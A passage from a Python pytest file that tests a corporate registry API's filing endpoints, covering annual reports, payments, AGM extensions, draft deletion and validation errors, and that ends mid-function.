def test_post_only_validate_ar_invalid_routing_slip(session, client, jwt):
    """Assert that a unpaid filing can be posted."""
    import copy
    identifier = 'CP7654321'
    factory_business(identifier)

    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business']['identifier'] = identifier
    ar['filing']['header']['routingSlipNumber'] = '1231313329988888'

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.UNPROCESSABLE_ENTITY
    assert rv.json.get('errors')
    assert rv.json['errors'][0]['error'] == "'1231313329988888' is too long"

    ar['filing']['header']['routingSlipNumber'] = '1'

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.UNPROCESSABLE_ENTITY
    assert rv.json.get('errors')


def test_post_validate_ar_valid_routing_slip(session, client, jwt):
    """Assert that a unpaid filing can be posted."""
    identifier = 'CP7654321'
    factory_business(identifier,
                     founding_date=(datetime.now(UTC) - datedelta.datedelta(years=2)),
                     last_ar_date=datetime(datetime.now(UTC).year - 1, 4, 20).date())

    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': identifier}
    annual_report_date = datetime(datetime.now(UTC).year, 2, 20).date()
    if annual_report_date > LegislationDatetime.now().date():
        annual_report_date = LegislationDatetime.now().date()
    ar['filing']['annualReport']['annualReportDate'] = annual_report_date.isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['header']['routingSlipNumber'] = '123131332'

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.OK
    assert not rv.json.get('errors')


@pytest.mark.parametrize('only_validate', [True, False])
def test_post_cod_with_empty_directors_array(session, client, jwt, only_validate):
    """Assert that a change of directors filing with empty directors array fails validation."""
    identifier = 'CP7654321'
    factory_business(identifier)

    cod = get_filing_template('changeOfDirectors', identifier)
    cod['filing']['changeOfDirectors'] = copy.deepcopy(CHANGE_OF_DIRECTORS)
    # Set empty directors array - this should fail validation due to minItems: 1 in schema
    cod['filing']['changeOfDirectors']['directors'] = []

    url = f'/api/v2/businesses/{identifier}/filings'
    if only_validate:
        url += '?only_validate=true'

    rv = client.post(url, json=cod, headers=create_header(jwt, [STAFF_ROLE], identifier))

    # Should fail validation with BAD_REQUEST or UNPROCESSABLE_ENTITY
    assert rv.status_code in (HTTPStatus.BAD_REQUEST, HTTPStatus.UNPROCESSABLE_ENTITY)
    assert rv.json.get('errors')
    # The error should mention directors array being empty or having minimum items requirement
    errors_str = str(rv.json['errors'])
    assert 'directors' in errors_str.lower() or 'minItems' in errors_str or 'minimum' in errors_str.lower()


@integration_payment
def test_post_valid_ar(session, client, jwt):
    """Assert that a filing can be completed up to payment."""
    from business_model.models import Filing
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )
    # check return
    assert rv.status_code == HTTPStatus.CREATED
    assert not rv.json.get('errors')
    assert rv.json['filing']['header']['filingId']
    assert rv.json['filing']['header']['paymentToken']
    assert rv.json['filing']['header']['paymentToken'] == '1'

    # check stored filing
    filing = Filing.get_filing_by_payment_token(rv.json['filing']['header']['paymentToken'])
    assert filing
    assert filing.status == Filing.Status.PENDING.value


def test_post_agm_extension_writes_granted_extension(session, requests_mock, client, jwt):
    """Assert the api replaces the extension numbers the form sent with the ones the rules grant."""
    from dateutil.relativedelta import relativedelta
    identifier = 'BC1234567'
    founding_date = LegislationDatetime.datenow() - relativedelta(months=12)
    business = factory_business(identifier,
                                founding_date=LegislationDatetime.as_legislation_timezone_from_date_str(
                                    founding_date.isoformat()),
                                entity_type=Business.LegalTypes.BCOMP.value)
    factory_business_mailing_address(business)
    filing = copy.deepcopy(FILING_HEADER)
    filing['filing']['header']['name'] = 'agmExtension'
    filing['filing']['business']['identifier'] = identifier
    filing['filing']['business']['legalType'] = Business.LegalTypes.BCOMP.value
    filing['filing']['agmExtension'] = {
        'year': str(founding_date.year + 1),
        'isFirstAgm': True,
        'extReqForAgmYear': False,
        # an older form sends its own maths; the api must not store them
        'totalApprovedExt': 12,
        'extensionDuration': 1,
        'expireDateApprovedExt': '2020-01-01'
    }
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 22222, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=filing,
                     headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.CREATED
    assert not rv.json.get('errors')
    granted = rv.json['filing']['agmExtension']
    assert granted['extensionDuration'] == 6
    assert granted['totalApprovedExt'] == 6
    assert granted['expireDateApprovedExt'] == (founding_date + relativedelta(months=24)).isoformat()

    stored = Filing.find_by_id(rv.json['filing']['header']['filingId'])
    assert stored.filing_json['filing']['agmExtension'] == granted


@integration_payment
def test_payment_header(session, client, jwt):
    """Assert that a filing can be completed up to payment."""
    from business_model.models import Filing
    identifier = 'CP7654321'
    payment_account = '12345'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    data = copy.deepcopy(FILING_HEADER)
    data['filing']['header']['name'] = 'specialResolution'
    data['filing']['specialResolution'] = SPECIAL_RESOLUTION

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=data,
                     headers=create_header(jwt, [STAFF_ROLE], identifier, **{'accountID': payment_account})
                     )
    # check return
    assert rv.status_code == HTTPStatus.CREATED
    assert not rv.json.get('errors')
    assert rv.json['filing']['header']['filingId']

    # check stored filing
    filing = Filing.find_by_id(rv.json['filing']['header']['filingId'])
    assert filing
    assert filing.payment_account == payment_account


@integration_payment
def test_cancel_payment_for_pending_filing(session, client, jwt):
    """Assert that a filing can be completed up to payment."""
    from business_model.models import Filing
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    # check return
    assert rv.status_code == HTTPStatus.CREATED
    assert not rv.json.get('errors')
    assert rv.json['filing']['header']['filingId']
    assert rv.json['filing']['header']['paymentToken']

    # check stored filing
    filing = Filing.get_filing_by_payment_token(rv.json['filing']['header']['paymentToken'])
    assert filing
    assert filing.status == Filing.Status.PENDING.value

    filing_id = rv.json['filing']['header']['filingId']
    rv = client.patch(f'/api/v2/businesses/{identifier}/filings/{filing_id}', json={},
                      headers=create_header(jwt, [STAFF_ROLE], identifier))
    assert rv.status_code == HTTPStatus.ACCEPTED
    assert not rv.json.get('errors')
    assert rv.json['filing']['header'].get('paymentToken', None) is None
    assert rv.json['filing']['header']['status'] == 'DRAFT'


@integration_payment
def test_post_valid_ar_with_routing_slip(session, client, jwt):
    """Assert that a filing can be completed up to payment."""
    from business_model.models import Filing
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['header']['routingSlipNumber'] = '123131332'

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    # check return
    assert rv.status_code == HTTPStatus.CREATED
    assert not rv.json.get('errors')
    assert rv.json['filing']['header']['filingId']
    assert rv.json['filing']['header']['paymentToken']

    # check stored filing
    filing = Filing.get_filing_by_payment_token(rv.json['filing']['header']['paymentToken'])
    assert filing
    assert filing.status == Filing.Status.PENDING.value


def test_post_valid_ar_failed_payment(monkeypatch, session, client, jwt):
    """Assert that a unpaid filing can be posted."""
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.datedelta(years=2)),
                                last_ar_date=datetime(datetime.now(UTC).year - 1, 4, 20).date()
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    annual_report_date = datetime(datetime.now(UTC).year, 2, 20).date()
    if annual_report_date > LegislationDatetime.now().date():
        annual_report_date = LegislationDatetime.now().date()
    ar['filing']['annualReport']['annualReportDate'] = annual_report_date.isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['business']['identifier'] = 'CP7654321'
    ar['filing']['business']['legalType'] = Business.LegalTypes.COOP.value

    old_svc = current_app.config.get('PAYMENT_SVC_URL')
    current_app.config['PAYMENT_SVC_URL'] = 'http://nowhere.localdomain'

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    current_app.config['PAYMENT_SVC_URL'] = old_svc
    assert rv.status_code == HTTPStatus.PAYMENT_REQUIRED
    assert rv.json.get('errors')
    assert rv.json['errors'][0]['message'] == 'unable to create invoice for payment.'


@integration_payment
def test_cancel_payment_failed_connection_pay_api(monkeypatch, session, client, jwt):
    """Assert that cancel payment failure returns error."""
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    # check return
    assert rv.status_code == HTTPStatus.CREATED
    assert not rv.json.get('errors')
    assert rv.json['filing']['header']['filingId']
    assert rv.json['filing']['header']['paymentToken']

    filing_id = rv.json['filing']['header']['filingId']

    old_svc = current_app.config.get('PAYMENT_SVC_URL')
    current_app.config['PAYMENT_SVC_URL'] = 'http://nowhere.localdomain'

    rv = client.patch(f'/api/v2/businesses/{identifier}/filings/{filing_id}',
                      json={},
                      headers=create_header(jwt, [STAFF_ROLE], identifier)
                      )

    current_app.config['PAYMENT_SVC_URL'] = old_svc
    assert rv.status_code == HTTPStatus.INTERNAL_SERVER_ERROR
    assert rv.json.get('errors')
    assert rv.json['errors'][0]['message'] == 'Unable to cancel payment for the filing.'


@integration_payment
def test_update_annual_report_to_a_business(session, client, jwt):
    """Assert that a filing can be updated if not paid."""
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['header']['date'] = (datetime.now(UTC).date() - datedelta.MONTH).isoformat()
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()
    filings = factory_filing(business, ar)
    ar['filing']['header']['date'] = datetime.now(UTC).date().isoformat()

    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filings.id}',
                    json=ar,
                    headers=create_header(jwt, [STAFF_ROLE], identifier)
                    )

    ar['filing']['header']['submitter'] = identifier
    ar['filing']['header']['date'] = rv.json['filing']['header']['date']
    assert rv.status_code == HTTPStatus.ACCEPTED
    assert rv.json['filing']['business'] == ar['filing']['business']
    assert rv.json['filing']['annualReport'] == ar['filing']['annualReport']
    assert rv.json['filing']['header']['filingId']
    assert rv.json['filing']['header']['submitter']
    assert rv.json['filing']['header']['paymentToken']


@integration_payment
@pytest.mark.parametrize('pay_status', [HTTPStatus.BAD_REQUEST, HTTPStatus.PAYMENT_REQUIRED])
def test_payment_failed(session, client, jwt, pay_status):
    """Assert that a failed call to a BCOL payment returns an error code and message."""
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    old_svc = current_app.config.get('PAYMENT_SVC_URL')
    current_app.config['PAYMENT_SVC_URL'] = old_svc + f'?__code={pay_status.value}'

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    current_app.config['PAYMENT_SVC_URL'] = old_svc

    # check return
    assert rv.status_code == HTTPStatus.PAYMENT_REQUIRED
    assert rv.json.get('errors')


def test_update_draft_ar(session, client, jwt):
    """Assert that a valid filing can be updated to a paid filing."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business']['identifier'] = identifier

    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filings.id}?draft=true',
                    json=ar,
                    headers=create_header(jwt, [STAFF_ROLE], identifier)
                    )

    assert rv.status_code == HTTPStatus.ACCEPTED
    assert rv.json['filing']['business'] == ar['filing']['business']
    assert rv.json['filing']['annualReport'] == ar['filing']['annualReport']
    assert not rv.json['filing']['header'].get('paymentToken')
    assert rv.json['filing']['header']['filingId'] == filings.id


def test_delete_filing_in_draft(session, client, jwt):
    """Assert that a draft filing can be deleted."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)
    headers = create_header(jwt, [STAFF_ROLE], identifier)

    rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filings.id}',
                       headers=headers
                       )

    assert rv.status_code == HTTPStatus.OK


def test_delete_draft_now_filing(session, client, jwt):
    """Assert that when a NoW from a temporary business is deleted, the business is unlinked and not deleted."""
    # set-up withdrawn boostrap FE filing
    today = datetime.now(UTC).date()
    future_effective_date = today + timedelta(days=5)
    future_effective_date = future_effective_date.isoformat()

    identifier = 'T1Li6MzdrK'
    headers = create_header(jwt, [STAFF_ROLE], identifier)
    temp_reg = RegistrationBootstrap()
    temp_reg._identifier = identifier
    temp_reg.save()
    json_data = copy.deepcopy(FILING_HEADER)
    json_data['filing']['header']['name'] = 'incorporationApplication'
    del json_data['filing']['business']
    temp_bus_filing_json = copy.deepcopy(INCORPORATION)
    temp_bus_filing_json['nameRequest']['legalType'] = 'BEN'
    json_data['filing']['incorporationApplication'] = temp_bus_filing_json
    temp_filing = factory_pending_filing(None, json_data)
    temp_filing.temp_reg = identifier
    temp_filing.effective_date = future_effective_date
    temp_filing.payment_completion_date = datetime.now(UTC).isoformat()
    temp_filing._status = Filing.Status.DRAFT.value
    temp_filing.skip_status_listener = True
    temp_filing.save()
    withdrawn_filing_id = temp_filing.id

    # set-up notice of withdrawal filing
    now_json_data = copy.deepcopy(FILING_HEADER)
    now_json_data['filing']['header']['name'] = 'noticeOfWithdrawal'
    del now_json_data['filing']['business']
    now_json_data['filing']['business'] = {
        "identifier": identifier,
        "legalType": 'BEN'
    }
    now_json_data['filing']['noticeOfWithdrawal'] = copy.deepcopy(SCHEMA_NOTICE_OF_WITHDRAWAL)
    now_json_data['filing']['noticeOfWithdrawal']['filingId'] = withdrawn_filing_id
    del now_json_data['filing']['header']['filingId']
    now_filing = factory_filing(None, now_json_data)
    now_filing.withdrawn_filing_id = withdrawn_filing_id
    now_filing.save()
    temp_filing.withdrawal_pending = True
    temp_filing.save()

    rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{now_filing.id}',
                       headers=headers
                       )

    # validate that the withdrawl_pending flag is set back to False
    assert rv.status_code == HTTPStatus.OK
    assert temp_filing.withdrawal_pending == False

    rv = client.get(f'/api/v2/businesses/{identifier}/filings',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    # validate that no NoW is embedded
    assert rv.status_code == HTTPStatus.OK
    assert 'noticeOfWithdrawal' not in rv.json['filing']


def test_delete_coop_ia_filing_in_draft_with_file_in_drs(session, client, jwt):
    """Assert that a draft filing can be deleted and DRS files are removed."""
    from legal_api.resources.v2.business.business_filings import business_filings

    identifier = 'T1234567'
    temp_reg = RegistrationBootstrap()
    temp_reg._identifier = identifier
    temp_reg.save()

    filing_json = copy.deepcopy(INCORPORATION_FILING_TEMPLATE)
    filing_json['filing']['business']['legalType'] = 'CP'
    del filing_json['filing']['incorporationApplication']['offices']['recordsOffice']
    del filing_json['filing']['incorporationApplication']['parties'][1]
    del filing_json['filing']['incorporationApplication']['shareStructure']
    del filing_json['filing']['incorporationApplication']['incorporationAgreement']
    filing_json['filing']['incorporationApplication']['cooperative'] = {
        'cooperativeAssociationType': 'CP'
    }

    rules_file_key = 'COOP-DS0000101951'
    memorandum_file_key = 'COOP-DS0000101952'
    filing_json['filing']['incorporationApplication']['cooperative']['rulesFileKey'] = rules_file_key
    filing_json['filing']['incorporationApplication']['cooperative']['memorandumFileKey'] = memorandum_file_key
    filing = factory_filing(Business(), filing_json, filing_type='incorporationApplication')
    filing.temp_reg = identifier
    filing.save()

    headers = create_header(jwt, [STAFF_ROLE], identifier)
    with patch.object(RegistrationBootstrapService, 'deregister_bootstrap', return_value=HTTPStatus.OK), \
            patch.object(RegistrationBootstrapService, 'delete_bootstrap', return_value=HTTPStatus.OK), \
            patch.object(business_filings.doc_service, 'delete_document') as mock_drs:
        rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filing.id}', headers=headers)

    assert rv.status_code == HTTPStatus.OK
    assert mock_drs.call_count == 2


def test_delete_continuation_in_filing_with_authorization_files_in_draft(session, client, jwt):
    """Assert that a draft continuationIn filing can be deleted and authorization files are removed from DRS."""
    from legal_api.resources.v2.business.business_filings import business_filings

    identifier = 'CP1234568'

    b = factory_business(identifier)
    filing_json = copy.deepcopy(FILING_HEADER)
    filing_json['filing']['header']['name'] = 'continuationIn'
    filing_json['filing']['business']['legalType'] = 'CP'
    filing_json['filing']['continuationIn'] = {
        "foreignJurisdiction": {},
        "authorization": {
            "files": []
        }
    }
    file_key_1 = 'CORP-DS0000101951'
    file_key_2 = 'CORP-DS0000101952'
    filing_json['filing']['continuationIn']['authorization']['files'] = [
        {"fileKey": file_key_1},
        {"fileKey": file_key_2}
    ]
    filing = factory_filing(b, filing_json, filing_type='continuationIn')
    headers = create_header(jwt, [STAFF_ROLE], identifier)

    with patch.object(business_filings.doc_service, 'delete_document') as mock_drs:
        rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filing.id}', headers=headers)

    assert rv.status_code == HTTPStatus.OK
    assert mock_drs.call_count == 2


def test_delete_continuation_in_filing_with_affidavit_in_draft(session, client, jwt):
    """Assert that a draft continuationIn filing can be deleted and the affidavit file is removed from DRS."""
    from legal_api.resources.v2.business.business_filings import business_filings

    identifier = 'CP1234567'

    b = factory_business(identifier)
    filing_json = copy.deepcopy(FILING_HEADER)
    filing_json['filing']['header']['name'] = 'continuationIn'
    filing_json['filing']['business']['legalType'] = 'CP'
    filing_json['filing']['continuationIn'] = {
        "foreignJurisdiction": {},
        "authorization": {
            "files": []
        }
    }
    file_key = 'CORP-DS0000101953'
    filing_json['filing']['continuationIn']['foreignJurisdiction']['affidavitFileKey'] = file_key
    filing = factory_filing(b, filing_json, filing_type='continuationIn')
    headers = create_header(jwt, [STAFF_ROLE], identifier)

    with patch.object(business_filings.doc_service, 'delete_document') as mock_drs:
        rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filing.id}', headers=headers)

    assert rv.status_code == HTTPStatus.OK
    mock_drs.assert_called_once()


def test_delete_dissolution_filing_in_draft_with_file_in_drs(session, client, jwt):
    """Assert that a draft filing can be deleted and DRS file is removed."""
    from legal_api.resources.v2.business.business_filings import business_filings

    identifier = 'CP7654321'

    b = factory_business(identifier)
    filing_json = copy.deepcopy(FILING_HEADER)
    filing_json['filing']['header']['name'] = 'dissolution'
    filing_json['filing']['business']['legalType'] = 'CP'
    filing_json['filing']['dissolution'] = copy.deepcopy(DISSOLUTION)
    file_key = 'COOP-DS0000101954'
    filing_json['filing']['dissolution']['affidavitFileKey'] = file_key
    filing = factory_filing(b, filing_json, filing_type='dissolution')
    headers = create_header(jwt, [STAFF_ROLE], identifier)

    with patch.object(business_filings.doc_service, 'delete_document') as mock_drs:
        rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filing.id}', headers=headers)

    assert rv.status_code == HTTPStatus.OK
    mock_drs.assert_called_once()


def test_delete_filing_block_completed(session, client, jwt):
    """Assert that a completed filing cannot be deleted."""
    import copy
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    filings = factory_completed_filing(business, ar)

    rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filings.id}',
                       headers=create_header(jwt, [STAFF_ROLE], identifier)
                       )

    assert rv.status_code == HTTPStatus.FORBIDDEN


def test_delete_filing_no_filing_id(client, jwt):
    """Assert that a call without an ID is a BAD_REQUEST."""
    identifier = 'CP7654321'
    rv = client.delete(f'/api/v2/businesses/{identifier}/filings',
                       headers=create_header(jwt, [STAFF_ROLE], identifier)
                       )

    assert rv.status_code == HTTPStatus.BAD_REQUEST


def test_delete_filing_missing_filing_id(client, jwt):
    """Assert that trying to delete a non-existant filing returns a 404."""
    identifier = 'CP7654321'
    rv = client.delete(f'/api/v2/businesses/{identifier}/filings/123451234512345',
                       headers=create_header(jwt, [STAFF_ROLE], identifier)
                       )

    assert rv.status_code in (HTTPStatus.NOT_FOUND, HTTPStatus.INTERNAL_SERVER_ERROR)


def test_delete_filing_not_authorized(session, client, jwt):
    """Assert that a users is authorized to delete a filing."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)
    headers = create_header(jwt, ['BAD ROLE'], identifier)

    rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filings.id}', headers=headers)

    assert rv.status_code == HTTPStatus.FORBIDDEN


def test_patch_filing_not_authorized(session, client, jwt):
    """Assert a user without edit access to the business gets 403 when resetting a filing."""
    identifier = 'CP7654321'
    business = factory_business(identifier)
    filing = factory_filing(business, ANNUAL_REPORT)
    headers = create_header(jwt, ['BAD ROLE'], identifier)

    rv = client.patch(f'/api/v2/businesses/{identifier}/filings/{filing.id}', json={}, headers=headers)

    assert rv.status_code == HTTPStatus.FORBIDDEN


ULC_LTD_DELETION_LOCKED_MESSAGE: Final = 'You must complete this alteration filing to become a BC Benefit Company.'
GENERIC_DELETION_LOCKED_MESSAGE: Final = 'This filing cannot be deleted at this moment.'


@pytest.mark.parametrize(
    'legal_type,deletion_locked,message',
    [
        (Business.LegalTypes.COMP, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.CONTINUE_IN, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.CO_1860, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.CO_1862, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.CO_1878, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.CO_1890, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.CO_1897, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.BC_ULC_COMPANY, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.ULC_CONTINUE_IN, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.ULC_CO_1860, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.ULC_CO_1862, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.ULC_CO_1878, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.ULC_CO_1890, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.ULC_CO_1897, True, ULC_LTD_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.ULC_CO_1897, False, None),
        (Business.LegalTypes.COOP, True, GENERIC_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.COOP, False, None),
        (Business.LegalTypes.BCOMP, True, GENERIC_DELETION_LOCKED_MESSAGE),
        (Business.LegalTypes.BCOMP, False, None),
    ])
def test_deleting_filings_deletion_locked(session, client, jwt, legal_type, deletion_locked, message):
    """Assert that filing cannot be deleted with deletion_locked flag."""
    identifier = 'BC7654321'
    business = factory_business(identifier, entity_type=legal_type.value)
    filing = factory_filing(business, ALTERATION_FILING_TEMPLATE, filing_type='alteration')

    if deletion_locked:
        filing.deletion_locked = True
        filing.save()

    headers = create_header(jwt, [STAFF_ROLE], identifier)
    rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filing.id}', headers=headers)
    if deletion_locked:
        assert rv.status_code == HTTPStatus.UNAUTHORIZED
        assert rv.json.get('message') == message
    else:
        assert rv.status_code == HTTPStatus.OK


def test_update_ar_with_a_missing_filing_id_fails(session, client, jwt):
    """Assert that updating a missing filing fails."""
    import copy
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.datedelta(years=2)),
                                last_ar_date=datetime(datetime.now(UTC).year - 1, 4, 20).date()
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': identifier}
    annual_report_date = datetime(datetime.now(UTC).year, 2, 20).date()
    if annual_report_date > datetime.now(UTC).date():
        annual_report_date = datetime.now(UTC).date()
    ar['filing']['annualReport']['annualReportDate'] = annual_report_date.isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    filings = factory_completed_filing(business, ar)

    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filings.id+1}',
                    json=ar,
                    headers=create_header(jwt, [STAFF_ROLE], identifier)
                    )

    assert rv.status_code == HTTPStatus.NOT_FOUND


def test_update_ar_with_a_missing_business_id_fails(session, client, jwt):
    """Assert that updating to a non-existant business fails."""
    import copy
    identifier = 'CP7654321'
    invalid_business_identifier = 'CP0000001'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': invalid_business_identifier}
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    filings = factory_completed_filing(business, ar)

    rv = client.put(f'/api/v2/businesses/{invalid_business_identifier}/filings/{filings.id+1}',
                    json=ar,
                    headers=create_header(jwt, [STAFF_ROLE], identifier)
                    )

    assert rv.status_code == HTTPStatus.BAD_REQUEST
    assert rv.json['errors'][0] == {'message': 'A valid business is required.'}


def test_update_ar_with_a_different_business_id_fails(session, client, jwt):
    """Assert that updating to a non-existant business fails."""
    import copy
    identifier = 'CP7654321'
    business = factory_business(identifier,
                                founding_date=(datetime.now(UTC) - datedelta.YEAR)
                                )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': identifier}
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    filings = factory_completed_filing(business, ar)
    identifier = 'CP0000001'

    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filings.id+1}',
                    json=ar,
                    headers=create_header(jwt, [STAFF_ROLE], identifier)
                    )

    assert rv.status_code == HTTPStatus.BAD_REQUEST
    assert rv.json['errors'][0] == {'message': 'filing/business/identifier does not equal the identifier in the request path.'}


def test_update_ar_with_missing_json_body_fails(session, client, jwt):
    """Assert that updating a filing with no JSON body fails."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)

    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filings.id+1}',
                    json=None,
                    headers=create_header(jwt, [STAFF_ROLE], identifier)
                    )

    assert rv.status_code in (HTTPStatus.BAD_REQUEST, HTTPStatus.UNSUPPORTED_MEDIA_TYPE)

    if rv.status_code == HTTPStatus.UNSUPPORTED_MEDIA_TYPE:
